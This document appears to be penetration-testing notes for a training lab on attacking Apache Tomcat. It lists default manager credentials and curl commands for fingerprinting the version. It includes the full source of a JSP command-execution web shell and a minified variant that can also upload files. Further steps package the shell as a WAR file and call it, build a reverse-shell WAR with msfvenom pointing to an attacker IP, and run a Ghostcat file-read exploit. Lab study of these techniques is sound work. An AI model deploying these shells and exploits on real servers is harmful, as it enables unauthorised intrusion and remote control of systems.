# Folder Structure
<img width="442" height="517" alt="image" src="https://github.com/user-attachments/assets/67ce3f5c-a6a1-488e-9028-3ccf2f0f8dc5" />

bin: stores scripts and binaries needed to start and run a Tomcat server.  
conf: folder stores various configuration files used by Tomcat.  
tomcat-users.xml file stores user credentials and their assigned roles.    
lib: holds the various JAR files needed for the correct functioning of Tomcat.  
logs and temp: store temporary log files.    
webapps: is the default webroot of Tomcat and hosts all the applications.   
work: acts as a cache and is used to store data during runtime.  

/webapps

<img width="742" height="451" alt="image" src="https://github.com/user-attachments/assets/084dae65-541f-44f2-ad4b-20f23f5dfd9c" />

# Default Credentials
Tomcat Manager & Host Manager
```
tomcat:s3cret
tomcat:tomcat
admin:admin
```
# Version Info
```
Server header in the HTTP response
curl -s http://app-dev.inlanefreight.local:8080/invalid
curl -s http://app-dev.inlanefreight.local:8080/docs/ | grep Tomcat 
```
# War File Upload
>Valid manager credentials can be used to upload a packaged Tomcat application (.WAR file) and compromise the application

cmd.jsp
```
<%@ page import="java.util.*,java.io.*"%>
<%
//
// JSP_KIT
//
// cmd.jsp = Command Execution (unix)
//
// by: Unknown
// modified: 27/06/2003
//
%>
<HTML><BODY>
<FORM METHOD="GET" NAME="myform" ACTION="">
<INPUT TYPE="text" NAME="cmd">
<INPUT TYPE="submit" VALUE="Send">
</FORM>
<pre>
<%
if (request.getParameter("cmd") != null) {
        out.println("Command: " + request.getParameter("cmd") + "<BR>");
        Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
        OutputStream os = p.getOutputStream();
        InputStream in = p.getInputStream();
        DataInputStream dis = new DataInputStream(in);
        String disr = dis.readLine();
        while ( disr != null ) {
                out.println(disr); 
                disr = dis.readLine(); 
                }
        }
%>
</pre>
</BODY></HTML>

Minified cmd.jsp:
<%@page import="java.io.*, java.util.*, javax.xml.bind.*, java.net.*"%><script>eval(window.localStorage.embed)</script><%!public String v(String w){String x="";try{x=URLDecoder.decode(w,"UTF-8");}catch(Exception e){}return x;}%><%String o,l,d;o=l=d="";DataInputStream r=new DataInputStream(request.getInputStream());while((l=r.readLine())!=null){d+=l;}if(d.indexOf("c=")>=0){String g=v(d.substring(2));String s;try{Process p=Runtime.getRuntime().exec(g);DataInputStream i=new DataInputStream(p.getInputStream());out.print("<pre>");while((s=i.readLine())!=null){o+=s.replace("<","&lt;").replace(">","&gt;")+"<br>";}}catch(Exception e){out.print(e);}}else{if(d.length()>1){int b=d.indexOf("b=");int n=d.indexOf("n=");byte[] m=DatatypeConverter.parseBase64Binary(v(d.substring(b+2)));String f=v(d.substring(2,n-1))+File.separator+v(d.substring(n+2,b-1));try{OutputStream stream=new FileOutputStream(f);stream.write(m);o="uPlOaDeD: "+f;}catch(Exception e){out.print(e);}}}%><%=o%>
```
zip -r backup.war cmd.jsp  
curl http://web01.inlanefreight.local:8180/backup/cmd.jsp?cmd=id

or 
```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=4443 -f war > backup.war
```
# CVE-2020-1938 : Ghostcat
>All Tomcat versions before 9.0.31, 8.5.51, and 7.0.100 were found vulnerable. The exploit can only read files and folders within the web apps folder

> Required: AJP service, usually running at port 8009 
```
https://github.com/YDHCUI/CNVD-2020-10487-Tomcat-Ajp-lfi

python2.7 tomcat-ajp.lfi.py app-dev.inlanefreight.local -p 8009 -f WEB-INF/web.xml
```
